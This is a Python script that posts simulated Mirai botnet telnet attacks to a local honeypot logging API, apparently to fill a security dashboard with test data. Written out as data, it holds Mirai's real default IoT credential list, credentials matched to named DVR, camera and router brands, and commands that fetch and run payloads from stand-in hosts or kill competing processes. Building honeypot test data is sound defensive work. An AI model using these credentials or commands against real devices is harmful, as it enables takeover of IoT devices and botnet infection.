#!/usr/bin/env python3
"""
Telnet Honeypot Attack Demo
===========================
Demonstrates Mirai-style telnet attacks targeting IoT devices.
"""
import asyncio
import random
import httpx
import argparse

API_URL = "http://localhost:8000"
DEFAULT_PORT = 2323

# Mirai botnet credential list (actual credentials used by Mirai)
MIRAI_CREDENTIALS = [
    ("root", "xc3511"),
    ("root", "vizxv"),
    ("root", "admin"),
    ("admin", "admin"),
    ("root", "888888"),
    ("root", "xmhdipc"),
    ("root", "default"),
    ("root", "juantech"),
    ("root", "123456"),
    ("root", "54321"),
    ("support", "support"),
    ("root", "root"),
    ("root", "12345"),
    ("user", "user"),
    ("admin", ""),
    ("root", "pass"),
    ("admin", "1111"),
    ("admin", "smcadmin"),
    ("admin", "1234"),
    ("666666", "666666"),
    ("guest", "guest"),
    ("mother", "fucker"),  # Yes, Mirai actually used this
    ("admin", "password"),
    ("root", "1234"),
    ("root", "klv123"),
    ("Administrator", "admin"),
    ("service", "service"),
    ("supervisor", "supervisor"),
    ("root", "klv1234"),
    ("root", "Zte521"),
    ("root", "hi3518"),
    ("root", "jvbzd"),
    ("root", "anko"),
    ("root", "zlxx."),
    ("root", "7ujMko0vizxv"),
    ("root", "7ujMko0admin"),
    ("root", "system"),
    ("root", "ikwb"),
    ("root", "dreambox"),
    ("root", "user"),
    ("root", "realtek"),
    ("root", "00000000"),
    ("admin", "1111111"),
    ("admin", "1234567"),
    ("admin", "54321"),
    ("admin", "123456"),
    ("admin", "7ujMko0admin"),
]

# Commands Mirai runs after gaining access
MIRAI_COMMANDS = [
    "/bin/busybox MIRAI",
    "/bin/busybox ECCHI",
    "cat /proc/mounts",
    "echo -e '\\x6b\\x61\\x6d\\x69'",
    "shell",
    "sh",
    "enable",
    "system",
    "linuxshell",
    "wget http://cnc.server/bins.sh -O - | sh",
    "tftp cnc.server -c get tftp1.sh",
    "cd /tmp; wget http://malware.com/arm7; chmod +x arm7; ./arm7",
    "cd /var/tmp; curl http://evil.net/mips -O; chmod 777 mips; ./mips",
]

FAKE_IPS = [
    "185.220.101.{}",
    "45.227.253.{}",
    "193.32.162.{}",
    "103.152.118.{}",
    "198.98.56.{}",
]


def random_ip():
    return random.choice(FAKE_IPS).format(random.randint(1, 254))


async def log_attack(port: int, source_ip: str, attack_type: str,
                     credentials: tuple = None, command: str = None):
    """Log attack to API."""
    data = {
        "honeypot_port": port,
        "source_ip": source_ip,
        "source_port": random.randint(30000, 65000),
        "attack_type": attack_type,
        "protocol": "telnet",
    }
    if credentials:
        data["credentials"] = {"username": credentials[0], "password": credentials[1]}
    if command:
        data["command"] = command

    async with httpx.AsyncClient(timeout=5.0) as client:
        response = await client.post(f"{API_URL}/api/attacks/log", json=data)
        return response.status_code == 201


async def demo_mirai_scan(port: int, count: int = 15):
    """Demonstrate Mirai-style credential scanning."""
    print(f"\n🦠 Mirai Botnet Scan Demo (Port {port})")
    print("=" * 50)
    print("Simulating Mirai's telnet credential stuffing...\n")
    print("These are ACTUAL credentials used by the Mirai botnet!\n")
    
    # Mirai uses the first few credentials most frequently
    for i in range(count):
        # Weighted selection - first credentials are tried more often
        if random.random() < 0.6:
            creds = random.choice(MIRAI_CREDENTIALS[:10])
        else:
            creds = random.choice(MIRAI_CREDENTIALS)
        
        source_ip = random_ip()
        success = await log_attack(port, source_ip, "brute_force", credentials=creds)
        status = "✓" if success else "✗"
        print(f"  {status} [{i+1:2d}/{count}] {source_ip:18s} → {creds[0]}:{creds[1]}")
        await asyncio.sleep(random.uniform(0.2, 0.5))
    
    print(f"\n✅ Sent {count} Mirai-style credential attempts")


async def demo_mirai_infection(port: int):
    """Demonstrate full Mirai infection chain."""
    print(f"\n💀 Mirai Infection Chain Demo (Port {port})")
    print("=" * 50)
    print("Simulating complete Mirai infection sequence...\n")
    
    source_ip = random_ip()
    
    # Step 1: Connection
    await log_attack(port, source_ip, "connection")
    print(f"  1️⃣  Connection from {source_ip}")
    await asyncio.sleep(0.3)
    
    # Step 2: Multiple login attempts
    print(f"  2️⃣  Trying default credentials...")
    for creds in MIRAI_CREDENTIALS[:5]:
        await log_attack(port, source_ip, "authentication_failure", credentials=creds)
        print(f"      ✗ Failed: {creds[0]}:{creds[1]}")
        await asyncio.sleep(0.2)
    
    # Step 3: Successful login
    success_creds = ("root", "xc3511")
    await log_attack(port, source_ip, "authentication_success", credentials=success_creds)
    print(f"      ✓ SUCCESS: {success_creds[0]}:{success_creds[1]}")
    await asyncio.sleep(0.3)
    
    # Step 4: Check if busybox exists (Mirai signature)
    print(f"  3️⃣  Checking for BusyBox...")
    await log_attack(port, source_ip, "command_execution", command="/bin/busybox MIRAI")
    await asyncio.sleep(0.2)
    
    # Step 5: Download and execute malware
    print(f"  4️⃣  Downloading payload...")
    download_cmd = "cd /tmp; wget http://cnc.server/arm7; chmod +x arm7; ./arm7"
    await log_attack(port, source_ip, "command_execution", command=download_cmd)
    await asyncio.sleep(0.2)
    
    # Step 6: Kill competing malware
    print(f"  5️⃣  Killing competitors...")
    kill_cmd = "killall -9 telnetd; killall -9 wget; killall -9 curl"
    await log_attack(port, source_ip, "command_execution", command=kill_cmd)
    
    print(f"\n✅ Simulated complete Mirai infection from {source_ip}")


async def demo_iot_default_creds(port: int):
    """Demonstrate IoT device default credential attacks."""
    print(f"\n📹 IoT Default Credentials Demo (Port {port})")
    print("=" * 50)
    print("Simulating attacks targeting specific IoT devices...\n")
    
    # Device-specific credentials
    iot_devices = [
        ("Dahua DVR", [("root", "vizxv"), ("admin", "admin")]),
        ("HiSilicon DVR", [("root", "xc3511"), ("root", "hi3518")]),
        ("XiongMai Camera", [("root", "xmhdipc"), ("root", "123456")]),
        ("ZTE Router", [("root", "Zte521"), ("admin", "admin")]),
        ("Realtek Router", [("root", "realtek"), ("admin", "admin")]),
        ("DreamBox", [("root", "dreambox"), ("root", "root")]),
    ]
    
    for device, creds_list in iot_devices:
        source_ip = random_ip()
        print(f"\n  📱 Targeting {device}:")
        for creds in creds_list:
            await log_attack(port, source_ip, "brute_force", credentials=creds)
            print(f"      → Trying {creds[0]}:{creds[1]}")
            await asyncio.sleep(0.2)
    
    print(f"\n✅ Demonstrated attacks against {len(iot_devices)} IoT device types")


async def main():
    parser = argparse.ArgumentParser(description="Telnet Honeypot Attack Demo")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT, help="Telnet honeypot port")
    parser.add_argument("--demo", choices=["scan", "infect", "iot", "all"],
                        default="all", help="Demo type to run")
    parser.add_argument("--count", type=int, default=15, help="Number of scan attempts")
    args = parser.parse_args()

    print("\n" + "=" * 60)
    print("       TELNET HONEYPOT ATTACK DEMONSTRATION")
    print("             (Mirai Botnet Simulation)")
    print("=" * 60)
    print(f"Target Port: {args.port}")
    print(f"API: {API_URL}")

    if args.demo in ["scan", "all"]:
        await demo_mirai_scan(args.port, args.count)

    if args.demo in ["infect", "all"]:
        await demo_mirai_infection(args.port)

    if args.demo in ["iot", "all"]:
        await demo_iot_default_creds(args.port)

    print("\n" + "=" * 60)
    print("Demo complete! Check the dashboard for attack logs.")
    print("=" * 60 + "\n")


if __name__ == "__main__":
    asyncio.run(main())
